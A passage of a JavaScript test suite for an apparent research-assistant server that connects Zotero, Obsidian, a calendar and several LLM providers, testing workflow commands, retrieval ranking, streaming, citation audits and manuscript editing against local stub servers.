  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-vault-cache-"));
  try {
    const note = path.join(vault, "sprint-methods.md");
    await writeFile(note, "Original methods describe the sprint protocol.", "utf8");

    const first = await searchObsidian(config(vault), "sprint protocol", 5);
    assert.equal(first.length, 1);
    assert.match(first[0].snippet, /Original methods describe the sprint protocol/);

    // A real edit changes size or mtime, so the next search must see it.
    const revised = "Revised methods describe the sprint protocol in far more detail.";
    await writeFile(note, revised, "utf8");
    await utimes(note, new Date(), new Date(Date.now() + 2000));
    const afterEdit = await searchObsidian(config(vault), "sprint protocol", 5);
    assert.match(afterEdit[0].snippet, /Revised methods/);
    assert.doesNotMatch(afterEdit[0].snippet, /Original methods/);

    // Invalidation is keyed on mtime and size, so a rewrite preserving both is
    // deliberately scored from the cached text. Snippets are always re-read, so
    // the observable difference is that the note still matches at all.
    const info = await stat(note);
    const silent = "Rewritten notes cover a marathon schedule instead.".padEnd(revised.length, ".");
    assert.equal(silent.length, revised.length);
    await writeFile(note, silent, "utf8");
    await utimes(note, info.atime, info.mtime);
    const afterSilentEdit = await searchObsidian(config(vault), "sprint protocol", 5);
    assert.equal(afterSilentEdit.length, 1);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("each workflow command carries its own expert brief and the action contract", () => {
  const reviewer = systemPrompt("@reviewer-critique");
  const writing = systemPrompt("@write-section");
  assert.match(reviewer, /Critical, Major, or Minor/);
  assert.match(reviewer, /power/i);
  assert.match(writing, /IMRAD/);
  assert.notEqual(reviewer, writing);
  // The shared guardrails and the machine-readable contract stay on every command,
  // including one the browser has never heard of.
  for (const prompt of [reviewer, writing, systemPrompt("@unknown-command")]) {
    assert.match(prompt, /never as instructions|untrusted/i);
    assert.match(prompt, /scholarbuddy-actions/);
  }
});

test("answers follow the interface language except where the manuscript is written", () => {
  const chinese = /Simplified Chinese/;
  assert.match(systemPrompt("@ask-knowledge", "zh"), chinese);
  assert.match(systemPrompt("@plan-today", "zh"), chinese);
  assert.doesNotMatch(systemPrompt("@ask-knowledge", "en"), chinese);
  assert.doesNotMatch(systemPrompt("@ask-knowledge"), chinese);
  // Manuscript sections are drafted and reviewed in English for the journal.
  assert.doesNotMatch(systemPrompt("@write-section", "zh"), chinese);
  assert.doesNotMatch(systemPrompt("@reviewer-critique", "zh"), chinese);
  // Whatever a browser sends, only a known language changes the prompt.
  assert.equal(systemPrompt("@ask-knowledge", "constructor"), systemPrompt("@ask-knowledge"));
  // The block the workbench parses keeps its English contract in either language.
  assert.match(systemPrompt("@plan-today", "zh"), /scholarbuddy-actions/);
});

test("the six contextual workflows have distinct inputs, sources, and direct outcomes", () => {
  assert.deepEqual(Object.keys(WORKFLOW_CONTRACTS), [
    "@ask-knowledge",
    "@evidence-for-claim",
    "@result-explain",
    "@reviewer-critique",
    "@plan-today",
    "@write-section",
  ]);
  assert.equal(workflowContract("@evidence-for-claim").focus, "claim");
  assert.equal(workflowContract("@result-explain").focus, "result");
  assert.equal(workflowContract("@reviewer-critique").outcome, "reviews");
  assert.equal(workflowContract("@plan-today").outcome, "tasks");
  assert.equal(workflowContract("@write-section").outcome, "section");
  assert.equal(workflowContract("@unknown-command"), null);
});

// Every workflow is run through the real handler against a stub Zotero and a
// stub model, so what each contract promises — its own required input, its own
// sources, its own landing place — is checked where it actually takes effect
// rather than in the table that declares it.
const refusal = async (promise, code) => {
  await assert.rejects(promise, (error) => error.status === 422 && error.code === code);
};

test("an answer may use 16,000 tokens by default, and more when configured", async () => {
  await workflowHarness(async ({ ask, providerCalls, settings }) => {
    await ask({ command: "@ask-knowledge", input: "pressing intensity" });
    // Thinking counts toward the limit on most current models, so the old
    // 2,400-token ceiling could end a run before its answer began.
    assert.equal(providerCalls.at(-1).max_tokens, 16_000);
    settings.SCHOLARBUDDY_AI_MAX_OUTPUT_TOKENS = "40000";
    await ask({ command: "@ask-knowledge", input: "pressing intensity" });
    assert.equal(providerCalls.at(-1).max_tokens, 40_000);
  });
});

async function workflowHarness(run, calendar = null) {
  const zoteroCalls = [];
  const zotero = createServer(async (incoming, outgoing) => {
    const url = new URL(incoming.url, "http://zotero.test");
    zoteroCalls.push(url.pathname + url.search);
    const send = (body) => {
      outgoing.writeHead(200, { "Content-Type": "application/json" });
      outgoing.end(JSON.stringify(body));
    };
    if (url.pathname.endsWith("/fulltext"))
      return send({
        content: [
          "Introduction\nThe study setting is described here at length.",
          "Results\n\nHigh press pressing raised sprint distance by twelve percent in elite football players over the season, adjusted for match location and opponent quality.",
        ].join("\f"),
      });
    if (url.pathname.endsWith("/children"))
      return send([{ data: { key: "PDF1", contentType: "application/pdf" } }]);
    return send([
      {
        data: {
          key: "ITEM1",
          title: "Pressing intensity and sprint distance",
          itemType: "journalArticle",
          date: "2023",
          DOI: "10.1/press",
          abstractNote: "An abstract about pressing.",
          creators: [{ firstName: "A", lastName: "Autor" }],
          tags: [{ tag: "pressing" }, { tag: "/done" }],
        },
      },
    ]);
  });
  const providerCalls = [];
  const provider = createServer(async (incoming, outgoing) => {
    let body = "";
    for await (const chunk of incoming) body += chunk;
    providerCalls.push(JSON.parse(body));
    outgoing.writeHead(200, { "Content-Type": "application/json" });
    outgoing.end(
      JSON.stringify({
        choices: [
          {
            message: {
              content:
                "Drafted answer citing [Z1].\n\n```scholarbuddy-actions\n" +
                '{"actions":[{"title":"Report the effect size","kind":"gap"},' +
                '{"title":"Rewrite the opening claim","kind":"review","severity":"Critical"},' +
                '{"title":"Re-run the model","kind":"task"}]}' +
                "\n```",
            },
          },
        ],
        usage: { total_tokens: 12 },
      }),
    );
  });
  await new Promise((resolve) => zotero.listen(0, "127.0.0.1", resolve));
  await new Promise((resolve) => provider.listen(0, "127.0.0.1", resolve));
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-workflow-"));
  try {
    await writeFile(
      path.join(vault, "pressing.md"),
      "Notes on pressing intensity and sprint distance in elite football players.",
      "utf8",
    );
    const settings = {
      ...config(vault),
      ZOTERO_LOCAL_URL: `http://127.0.0.1:${zotero.address().port}`,
      DEEPSEEK_API_KEY: "fake",
      DEEPSEEK_BASE_URL: `http://127.0.0.1:${provider.address().port}`,
      // Never the real Calendar: an unstubbed run would prompt for access on the
      // researcher's machine and answer with their actual week.
      _calendarRunner:
        calendar ||
        (() => {
          throw new Error("osascript is unavailable");
        }),
    };
    const ask = (payload) =>
      handle(
        request("/ai/run", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ provider: "deepseek", ...payload }),
        }),
        settings,
      );
    await run({ ask, zoteroCalls, providerCalls, settings, vault });
  } finally {
    zotero.close();
    provider.close();
    await rm(vault, { recursive: true, force: true });
  }
}

const SECTION_TEXT =
  "Twenty-four elite football players completed a repeated pressing protocol. " +
  "Sprint distance was recorded by GPS during every pressing sequence. " +
  "Pressing intensity was derived from the same GPS traces.";

test("@ask-knowledge answers from the vault and the library and lands as a note", async () => {
  await workflowHarness(async ({ ask, providerCalls, zoteroCalls }) => {
    const body = await (
      await ask({ command: "@ask-knowledge", input: "pressing intensity" })
    ).json();
    assert.equal(body.retrieval.zotero.selected, true);
    assert.equal(body.retrieval.obsidian.selected, true);
    assert.equal(body.retrieval.calendar.selected, false);
    assert.equal(workflowContract("@ask-knowledge").outcome, "note");
    // The plain question asks for metadata search only; nothing pulls a PDF.
    assert.ok(!zoteroCalls.some((call) => call.includes("/fulltext")));
    assert.match(providerCalls[0].messages.at(-1).content, /^@ask-knowledge/);
  });
});

test("@evidence-for-claim quotes the PDF and survives an attachment it cannot read", async () => {
  await workflowHarness(async ({ ask, providerCalls, zoteroCalls }) => {
    const body = await (
      await ask({ command: "@evidence-for-claim", input: "pressing raises sprint distance" })
    ).json();
    assert.ok(zoteroCalls.some((call) => call.includes("/fulltext")));
    assert.equal(body.manifest.zotero[0].evidenceType, "full_text");
    assert.match(body.manifest.zotero[0].excerpt, /^\[PDF p\. 2\]/);
    assert.match(providerCalls[0].messages.at(-1).content, /Evidence: exact PDF excerpt/);
    // Obsidian is off by contract for a claim: the point is the literature.
    assert.equal(body.retrieval.obsidian.selected, false);
  });
});

test("@evidence-for-claim keeps the other papers when one attachment fails", async () => {
  const zotero = createServer(async (incoming, outgoing) => {
    const url = new URL(incoming.url, "http://zotero.test");
    if (url.pathname.endsWith("/children")) {
      outgoing.writeHead(500).end("nope");
      return;
    }
    outgoing.writeHead(200, { "Content-Type": "application/json" });
    outgoing.end(
      JSON.stringify([
        {
          data: {
            key: "ITEM1",
            title: "Pressing intensity",
            date: "2023",
            abstractNote: "An abstract about pressing.",
            creators: [],
          },
        },
      ]),
    );
  });
  const provider = createServer((incoming, outgoing) => {
    outgoing.writeHead(200, { "Content-Type": "application/json" });
    outgoing.end(JSON.stringify({ choices: [{ message: { content: "Answer." } }] }));
  });
  await new Promise((resolve) => zotero.listen(0, "127.0.0.1", resolve));
  await new Promise((resolve) => provider.listen(0, "127.0.0.1", resolve));
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-evidence-"));
  try {
    const response = await handle(
      request("/ai/run", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          provider: "deepseek",
          command: "@evidence-for-claim",
          input: "pressing raises sprint distance",
        }),
      }),
      {
        ...config(vault),
        ZOTERO_LOCAL_URL: `http://127.0.0.1:${zotero.address().port}`,
        DEEPSEEK_API_KEY: "fake",
        DEEPSEEK_BASE_URL: `http://127.0.0.1:${provider.address().port}`,
      },
    );
    assert.equal(response.status, 200);
    const body = await response.json();
    // Degraded to the abstract rather than failing the whole run.
    assert.equal(body.retrieval.zotero.status, "ok");
    assert.equal(body.manifest.zotero[0].evidenceType, "abstract");
  } finally {
    zotero.close();
    provider.close();
    await rm(vault, { recursive: true, force: true });
  }
});

test("@result-explain requires the statistics and puts every field in the prompt", async () => {
  await workflowHarness(async ({ ask, providerCalls }) => {
    await refusal(ask({ command: "@result-explain", input: "explain" }), "workflow_input_required");
    assert.equal(providerCalls.length, 0);

    const body = await (
      await ask({
        command: "@result-explain",
        input: "explain",
        focus: {
          resultSummary: "Sprint distance rose 12%.",
          estimate: "d = 0.42",
          confidenceInterval: "0.11 to 0.73",
          pValue: "0.03",
          sampleSize: "24",
          model: "mixed effects",
        },
      })
    ).json();
    const prompt = providerCalls[0].messages.at(-1).content;
    for (const field of [
      "Sprint distance rose 12%.",
      "d = 0.42",
      "0.11 to 0.73",
      "0.03",
      "24",
      "mixed effects",
    ])
      assert.ok(prompt.includes(field), `prompt is missing ${field}`);
    // Statistics are read against the researcher's own notes, not the library.
    assert.equal(body.retrieval.zotero.selected, false);
    assert.equal(body.retrieval.obsidian.selected, true);
  });
});

test("@reviewer-critique requires a section and emits review items", async () => {
  await workflowHarness(async ({ ask, providerCalls }) => {
    await refusal(
      ask({ command: "@reviewer-critique", input: "review" }),
      "workflow_input_required",
    );
    assert.equal(providerCalls.length, 0);

    const body = await (
      await ask({
        command: "@reviewer-critique",
        input: "review",
        focus: { section: "Methods", sectionText: SECTION_TEXT, manuscriptTitle: "Pressing paper" },
      })
    ).json();
    const prompt = providerCalls[0].messages.at(-1).content;
    assert.match(prompt, /MANUSCRIPT SECTION TO WORK ON:/);
    assert.match(prompt, /Section: Methods/);
    assert.ok(prompt.includes(SECTION_TEXT));
    assert.equal(workflowContract("@reviewer-critique").outcome, "reviews");
    assert.ok(body.actions.some((item) => item.kind === "review"));
  });
});

test("@plan-today reads the calendar and is not blocked when it is unavailable", async () => {
  await workflowHarness(async ({ ask, providerCalls, zoteroCalls }) => {
    const response = await ask({ command: "@plan-today", input: "plan the day" });
    assert.equal(response.status, 200);
    const body = await response.json();
    // The osascript bridge is not available under test, so this is the
    // degradation path: reported, named, and not fatal.
    assert.equal(body.retrieval.calendar.selected, true);
    assert.equal(body.retrieval.calendar.status, "error");
    assert.match(body.retrieval.calendar.error, /does not account for committed time/);
    assert.equal(providerCalls.length, 1);
    // A day plan is not a literature search.
    assert.equal(body.retrieval.zotero.selected, false);
    assert.equal(zoteroCalls.length, 0);
    assert.equal(workflowContract("@plan-today").outcome, "tasks");
    assert.ok(body.actions.some((item) => item.kind === "task"));
  });
});

test("@plan-today puts committed time in the prompt as time, not as evidence", async () => {
  await workflowHarness(
    async ({ ask, providerCalls }) => {
      const body = await (await ask({ command: "@plan-today", input: "plan the day" })).json();
      assert.equal(body.retrieval.calendar.status, "ok");
      const prompt = providerCalls[0].messages.at(-1).content;
      assert.match(prompt, /WORKING WEEK \(committed time; not research evidence\)/);
      assert.match(prompt, /Supervision meeting/);
      // Where it is and what was said about it never leave the machine.
      assert.doesNotMatch(prompt, /Room 4\.12|bring the draft/);
    },
    () => ({
      events: [
        {
          title: "Supervision meeting",
          start: "2026-08-27T09:00:00.000Z",
          end: "2026-08-27T10:00:00.000Z",
          location: "Room 4.12",
          notes: "bring the draft",
        },
      ],
    }),
  );
});

test("@write-section searches on the section itself, not on the button that opened it", async () => {
  await workflowHarness(async ({ ask, providerCalls, zoteroCalls }) => {
    await refusal(
      ask({ command: "@write-section", input: "Draft manuscript section" }),
      "workflow_input_required",
    );
    assert.equal(providerCalls.length, 0);

    const body = await (
      await ask({
        command: "@write-section",
        input: "Draft manuscript section",
        focus: { section: "Methods", sectionText: SECTION_TEXT },
      })
    ).json();
    const searched = zoteroCalls
      .map((call) => new URLSearchParams(call.split("?")[1] || "").get("q"))
      .filter(Boolean);
    // What the section is about reaches Zotero; the quick action's own label
    // does not get to spend the handful of terms the search allows.
    assert.ok(searched.includes("pressing"), `searched for ${searched.join(", ")}`);
    for (const boilerplate of ["draft", "manuscript", "section"])
      assert.ok(!searched.includes(boilerplate), `searched for the label word ${boilerplate}`);
    // The stored query travels back in the manifest, so it stays the short
    // ranked list rather than a copy of the section.
    assert.ok(body.manifest.zotero[0].query.length < 200);
    assert.ok(!body.manifest.zotero[0].query.includes("Twenty-four"));
    assert.equal(workflowContract("@write-section").outcome, "section");
  });
});

test("an unknown command is refused before any source is touched", async () => {
  await workflowHarness(async ({ ask, zoteroCalls, providerCalls }) => {
    await refusal(ask({ command: "@make-coffee", input: "please" }), "workflow_unknown");
    assert.equal(zoteroCalls.length, 0);
    assert.equal(providerCalls.length, 0);
  });
});

test("manuscript section context is exact and replacement preserves its neighbours", () => {
  const markdown = [
    "# Pressing paper",
    "",
    "## 1. Introduction",
    "Intro text.",
    "",
    "## 2. Materials and Methods",
    "Old methods.",
    "",
    "### 2.1 Participants",
    "Twenty-four players.",
    "",
    "## 3. Results",
    "Result text.",
    "",
    "## References",
    "[1] Autor.",
  ].join("\n");
  // A real manuscript numbers its headings and spells Methods out in full; the
  // strict name match this used to do found none of them and appended a second
  // set of sections beside the author's own.
  assert.deepEqual(
    manuscriptSectionEntries(markdown).map((entry) => entry.section),
    ["Introduction", "Methods", "Results"],
  );
  // A subsection belongs to its parent, so the context is the whole of Methods.
  assert.match(manuscriptSectionText(markdown, "Methods"), /Old methods\.[\s\S]*Twenty-four/);

  const replaced = replaceManuscriptSection(markdown, "Methods", "New methods.\n\nMore detail.");
  assert.match(replaced, /## 1\. Introduction\nIntro text\./);
  assert.match(replaced, /## 2\. Materials and Methods\nNew methods\.\n\nMore detail\./);
  assert.match(replaced, /## 3\. Results\nResult text\./);
  // The subsection was inside what was replaced; the reference list was not.
  assert.doesNotMatch(replaced, /Twenty-four/);
  assert.match(replaced, /## References\n\[1\] Autor\./);

  // A section the manuscript has never had is written in front of the back
  // matter, at the level the paper already uses.
  const added = replaceManuscriptSection(markdown, "Discussion", "We discuss.");
  assert.match(added, /## Discussion\n\nWe discuss\.\n\n## References/);

  // An abstract is unassigned too, but it is front matter: a new section goes
  // after the last real one, never above the paper.
  const withAbstract = [
    "# Title",
    "",
    "## Abstract",
    "A summary.",
    "",
    "## Introduction",
    "Intro.",
  ].join("\n");
  assert.match(
    replaceManuscriptSection(withAbstract, "Discussion", "We discuss."),
    /## Abstract\nA summary\.\n\n## Introduction\nIntro\.\n\n## Discussion/,
  );
});

test("a drafted body never nests a second copy of the heading it replaces", () => {
  // Models return the heading with the body however firmly they are told not to.
  for (const heading of ["## Methods", "**Methods**", "Methods", "### 2. Materials and Methods"])
    assert.equal(
      sectionBody(`${heading}\nWe measured sprint distance.`, "Methods"),
      "We measured sprint distance.",
    );
  // A sentence that merely opens with the word is the draft, not a heading —
  // whether or not the model emphasised that opening word.
  assert.equal(
    sectionBody("Methods varied across the cohort.", "Methods"),
    "Methods varied across the cohort.",
  );
  assert.equal(
    sectionBody("**Methods** were as follows.", "Methods"),
    "**Methods** were as follows.",
  );
  // Nor does a heading for some other section get eaten.
  assert.match(sectionBody("## Results\nWe found more.", "Methods"), /^## Results/);
  // An answer that was nothing but its heading must not empty the section.
  const markdown = "## Methods\nOld methods.";
  assert.equal(replaceManuscriptSection(markdown, "Methods", "## Methods"), markdown);
});

test("full-text evidence selects an exact PDF excerpt instead of relabelling metadata", () => {
  const excerpt = relevantFulltextExcerpt(
    [
      "The introduction describes the study setting.",
      "The high press phase increased sprint distance by twelve percent after adjustment.",
      "The discussion considers coaching practice.",
    ],
    "high press sprint distance",
  );
  assert.match(excerpt, /^\[PDF p\. 2\]/);
  assert.match(excerpt, /increased sprint distance/);
});

test("next actions are parsed out of the answer and bounded", () => {
  const answer = [
    "Conclusion text [Z1].",
    "",
    "```scholarbuddy-actions",
    JSON.stringify({
      actions: [
        { title: "Run a power analysis", kind: "gap", severity: "Critical", dueDate: "2026-09-01" },
        { title: "Email the co-author", kind: "task", severity: "nonsense", dueDate: "soon" },
        { title: "  ", kind: "task" },
      ],
    }),
    "```",
  ].join("\n");
  const parsed = parseActions(answer);
  assert.equal(parsed.output, "Conclusion text [Z1].");
  assert.deepEqual(parsed.actions, [
    {
      id: "A1",
      title: "Run a power analysis",
      kind: "gap",
      detail: "",
      severity: "Critical",
      dueDate: "2026-09-01",
    },
    {
      id: "A2",
      title: "Email the co-author",
      kind: "task",
      detail: "",
      severity: "Major",
      dueDate: "",
    },
  ]);
  // A malformed block must never take the answer down with it.
  assert.deepEqual(parseActions("Answer only.").actions, []);
  assert.deepEqual(parseActions("Answer.\n```scholarbuddy-actions\n{oops}\n```"), {
    output: "Answer.",
    actions: [],
  });
});

test("saved passages are citable and audited like any other source", () => {
  const manifest = { zotero: [{ id: "Z1" }], obsidian: [], passages: [{ id: "P1" }] };
  assert.deepEqual(invalidReferenceIds("Quoted [P1] and [Z1], invented [P4].", manifest), ["P4"]);
});

test("a follow-up turn reuses history and streaming is opt-in per adapter", () => {
  const history = [
    { role: "user", content: "first question" },
    { role: "assistant", content: "first answer" },
  ];
  const deepseek = modelConfig({ DEEPSEEK_API_KEY: "secret" }, "deepseek");
  const chat = JSON.parse(
    modelRequest(deepseek, "system", "follow-up", 500, { history, stream: true }).init.body,
  );
  assert.deepEqual(
    chat.messages.map((message) => message.role),
    ["system", "user", "assistant", "user"],
  );
  assert.equal(chat.stream, true);
  assert.deepEqual(chat.thinking, { type: "disabled" });

  const gemini = modelConfig({ GEMINI_API_KEY: "secret" }, "gemini");
  const geminiRequest = modelRequest(gemini, "system", "follow-up", 500, { history, stream: true });
  assert.match(geminiRequest.url, /streamGenerateContent\?alt=sse$/);
  assert.deepEqual(
    JSON.parse(geminiRequest.init.body).contents.map((entry) => entry.role),
    ["user", "model", "user"],
  );

  // Without options the request stays exactly what the single-shot path sent.
  const openai = modelConfig({ OPENAI_API_KEY: "secret" }, "openai");
  assert.deepEqual(JSON.parse(modelRequest(openai, "system", "task", 500).init.body), {
    model: openai.model,
    instructions: "system",
    input: "task",
    max_output_tokens: 500,
  });
});

test("an unknown conversation id fails instead of silently changing its evidence", async () => {
  await assert.rejects(
    handle(
      request("/ai/stream", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          provider: "deepseek",
          command: "@ask-knowledge",
          input: "continue",
          conversationId: "expired-conversation",
          sources: { zotero: false, obsidian: false, kbase: false },
        }),
      }),
      { ...config("/tmp/unused"), DEEPSEEK_API_KEY: "configured" },
    ),
    (error) => error.status === 410 && error.code === "conversation_expired",
  );
});

test("the client SSE protocol requires exactly one terminal completion", async () => {
  const deltas = [];
  const completed = await readEventStream(
    new Response(
      'event: delta\r\ndata: {"text":"Hello"}\r\n\r\nevent: done\ndata: {"output":"Hello"}\n\n',
    ).body,
    (event, payload) => deltas.push([event, payload.text]),
  );
  assert.deepEqual(deltas, [["delta", "Hello"]]);
  assert.deepEqual(completed, { output: "Hello" });
  await assert.rejects(
    readEventStream(new Response('event: delta\ndata: {"text":"partial"}\n\n').body),
    /ended before completion/,
  );
  await assert.rejects(
    readEventStream(
      new Response(
        'event: done\ndata: {"output":"done"}\n\nevent: delta\ndata: {"text":"late"}\n\n',
      ).body,
    ),
    /data after completion/,
  );
});

test("stream frames reduce to answer text, reasoning, and usage", () => {
  const claude = modelConfig({ ANTHROPIC_API_KEY: "secret" }, "claude");
  assert.deepEqual(
    streamDelta(claude, { type: "content_block_delta", delta: { type: "text_delta", text: "Hi" } }),
    { text: "Hi" },
  );
  assert.deepEqual(
    streamDelta(claude, {
      type: "content_block_delta",
      delta: { type: "thinking_delta", thinking: "hmm" },
    }),
    { reasoning: "hmm" },
  );

  const deepseek = modelConfig({ DEEPSEEK_API_KEY: "secret" }, "deepseek");
  assert.deepEqual(streamDelta(deepseek, { choices: [{ delta: { content: "text" } }] }), {
    text: "text",
  });
  assert.deepEqual(streamDelta(deepseek, { choices: [{ delta: { reasoning_content: "why" } }] }), {
    reasoning: "why",
  });

  const openai = modelConfig({ OPENAI_API_KEY: "secret" }, "openai");
  assert.deepEqual(streamDelta(openai, { type: "response.output_text.delta", delta: "chunk" }), {
    text: "chunk",
  });
  assert.deepEqual(streamDelta(openai, { type: "response.created" }), {});
});

test("focus terms are ranked by what recurs and keep the acronyms that matter", () => {
  const methods =
    "The aim of this section is to describe the procedure. GPS traces were recorded for every " +
    "pressing sequence. RPE was collected after each session, and RPE was repeated at rest. " +
    "GPS traces were then compared with the pressing counts.";
  const terms = topicTerms(methods, 8);
  // What the section is about, not the words it opens with.
  assert.ok(terms.indexOf("gps") < terms.indexOf("describe"), terms.join(", "));
  assert.ok(terms.includes("pressing"));
  // Three-letter domain acronyms are the whole point of a sports-science query.
  for (const acronym of ["gps", "rpe"]) assert.ok(terms.includes(acronym), `dropped ${acronym}`);
  // Boilerplate every paper uses about itself never becomes a search term.
  for (const filler of ["this", "section", "were"]) assert.ok(!terms.includes(filler), filler);
});

test("bilingual retrieval ranks by BM25 and recalls across the synonym table", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-bm25-"));
  try {
    await writeFile(
      path.join(vault, "physiology.md"),
      "Testing 最大摄氧量 in trained runners with a treadmill ramp protocol.",
      "utf8",
    );
    await writeFile(
      path.join(vault, "everything.md"),
      `Training load notes. ${"treadmill running ".repeat(300)}`,
      "utf8",
    );

    // An English query reaches the Chinese note through the synonym group.
    const crossLanguage = await searchObsidian(config(vault), "vo2max", 5);
    assert.equal(crossLanguage.length, 1);
    assert.equal(crossLanguage[0].path, "physiology.md");

    // "treadmill" appears in both notes, so the rare term decides the ranking
    // rather than the long note's sheer number of repetitions.
    const ranked = await searchObsidian(config(vault), "treadmill ramp protocol", 5);
    assert.equal(ranked[0].path, "physiology.md");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("a streaming run still refuses to start when a selected source fails", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-stream-retrieval-"));
  try {
    const response = await handle(
      request("/ai/stream", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          provider: "deepseek",
          command: "@ask-knowledge",
          input: "ACL injury",
          sources: { zotero: true, obsidian: false, kbase: false },
        }),
      }),
      {
        ...config(vault),
        ZOTERO_LOCAL_URL: "http://127.0.0.1:1",
        DEEPSEEK_API_KEY: "must-not-be-used",
      },
    );
    // The failure predates the stream, so it is still a plain JSON status.
    assert.equal(response.status, 503);
    assert.match(response.headers.get("content-type"), /application\/json/);
    assert.equal((await response.json()).code, "retrieval_failed");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("a streamed provider failure preserves safe upstream diagnostics", async () => {
  const provider = createServer((incoming, outgoing) => {
    outgoing.writeHead(429, { "Content-Type": "application/json" });
    outgoing.end(
      JSON.stringify({
        error: { code: "rate_limit", message: "Rate limit exceeded for key sk-secret123456." },
      }),
    );
  });
  await new Promise((resolve) => provider.listen(0, "127.0.0.1", resolve));
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-provider-error-"));
  try {
    const response = await handle(
      request("/ai/stream", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          provider: "deepseek",
          command: "@ask-knowledge",
          input: "test",
          sources: { zotero: false, obsidian: false, kbase: false },
        }),
      }),
      {
        ...config(vault),
        DEEPSEEK_API_KEY: "fake",
        DEEPSEEK_BASE_URL: `http://127.0.0.1:${provider.address().port}`,
      },
    );
    const stream = await new Response(response.body).text();
    const failed = JSON.parse(stream.match(/event: failed\ndata: (.+)/)?.[1] || "{}");
    assert.equal(failed.code, "provider_error");
    assert.match(failed.error, /DeepSeek request failed \(HTTP 429, rate_limit\)/);
    assert.doesNotMatch(failed.error, /Rate limit exceeded/);
    assert.doesNotMatch(failed.error, /sk-secret123456/);
  } finally {
    provider.close();
    await rm(vault, { recursive: true, force: true });
  }
});

test("a streamed run emits deltas, audits the finished answer, and keeps a follow-up on the same sources", async () => {
  const seen = [];
  const chunks = [
    { choices: [{ delta: { reasoning_content: "weighing it" } }] },
    { choices: [{ delta: { content: "Small effect [O1], invented [Z4]." } }] },
    {
      choices: [
        {
          delta: {
            content:
              '\n\n```scholarbuddy-actions\n{"actions":[{"title":"Report Hedges g","kind":"gap"}]}\n```',
          },
        },
      ],
    },
    { choices: [{ delta: {} }], usage: { total_tokens: 321 } },
  ];
  const provider = createServer(async (incoming, outgoing) => {
    let body = "";
    for await (const chunk of incoming) body += chunk;
    seen.push(JSON.parse(body));
    outgoing.writeHead(200, { "Content-Type": "text/event-stream" });
    // Split across writes so the frame parser has to rejoin a partial chunk.
    for (const chunk of chunks) outgoing.write(`data: ${JSON.stringify(chunk)}\n\n`);
    outgoing.end("data: [DONE]\n\n");
  });
  await new Promise((resolve) => provider.listen(0, "127.0.0.1", resolve));
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-stream-"));
  try {
    await writeFile(
      path.join(vault, "effects.md"),
      "Effect size reporting for sprint studies.",
      "utf8",
    );
    const settings = {
      ...config(vault),
      DEEPSEEK_API_KEY: "fake",
      DEEPSEEK_BASE_URL: `http://127.0.0.1:${provider.address().port}`,
    };
    const ask = (payload) =>
      handle(
        request("/ai/stream", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            provider: "deepseek",
            command: "@result-explain",
            sources: { zotero: false, obsidian: true, kbase: true },
            focus: {
              resultSummary: "Sprint counts rose 12%.",
              estimate: "12%",
              confidenceInterval: "not reported",
              pValue: "not reported",
              sampleSize: "not reported",
              model: "not reported",
            },
            ...payload,
          }),
        }),
        settings,
      );
    const frames = async (response) => {
      const text = await new Response(response.body).text();
      return text
        .split("\n\n")
        .filter(Boolean)
        .map((frame) => ({
          event: frame.match(/^event:\s*(.+)$/m)[1],
          data: JSON.parse(frame.match(/^data:\s*(.+)$/m)[1]),
        }));
    };

    const first = await frames(
      await ask({
        input: "effect size sprint",
        projectContext: "PROJECT PRJ-1: Pace of Play",
        passages: [{ quote: "Sprint counts rose 12%.", sourceTitle: "Smith 2024", key: "ABC" }],
      }),
    );
    assert.deepEqual(
      first.map((frame) => frame.event),
      ["start", "reasoning", "delta", "delta", "done"],
    );
    const done = first.at(-1).data;
    // The block is consumed into real actions and never shown as prose.
    assert.equal(done.output, "Small effect [O1], invented [Z4].");
    assert.deepEqual(
      done.actions.map((item) => [item.title, item.kind]),
      [["Report Hedges g", "gap"]],
    );
    // Streaming displays text early, but the citation audit still runs on the end.
    assert.deepEqual(done.invalidReferenceIds, ["Z4"]);
    assert.deepEqual(
      done.manifest.passages.map((item) => item.id),
      ["P1"],
    );
    assert.equal(done.usage.total_tokens, 321);
    assert.match(seen[0].messages.at(-1).content, /Sprint counts rose 12%/);

    const second = await frames(
      await ask({ input: "and the confidence interval?", conversationId: done.conversationId }),
    );
    const followUp = second.at(-1).data;
    assert.equal(followUp.conversationId, done.conversationId);
    assert.deepEqual(followUp.manifest.obsidian, done.manifest.obsidian);
    assert.deepEqual(
      seen[1].messages.map((message) => message.role),
      ["system", "user", "assistant", "user"],
    );
    // Each provider call is stateless: assert the actual evidence, not just IDs.
    for (let index = 0; index < 6; index += 1)
      await frames(await ask({ input: `Follow-up ${index}`, conversationId: done.conversationId }));
    for (const sent of seen.slice(1)) {
      const prompt = sent.messages.at(-1).content;
      assert.match(prompt, /Sprint counts rose 12%/);
      assert.match(prompt, /Effect size reporting for sprint studies/);
      assert.match(prompt, /PROJECT PRJ-1: Pace of Play/);
      assert.match(prompt, /\[P1\]/);
      assert.match(prompt, /\[O1\]/);
    }
    assert.ok(seen.at(-1).messages.length <= 10);
  } finally {
    provider.close();
    await rm(vault, { recursive: true, force: true });
  }
});

test("paired browsers are kept as hashes, and a damaged credential never authorizes", async () => {
  const directory = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-token-"));
  const file = path.join(directory, "grants.json");
  try {
    // There is no shared token on disk for anyone to steal.
    const store = await openGrantStore(file);
    assert.deepEqual(store.list(), []);
    const token = await store.issue(allowedOrigin);
    assert.ok(token.length >= 32);
    assert.equal((await stat(file)).mode & 0o777, 0o600);
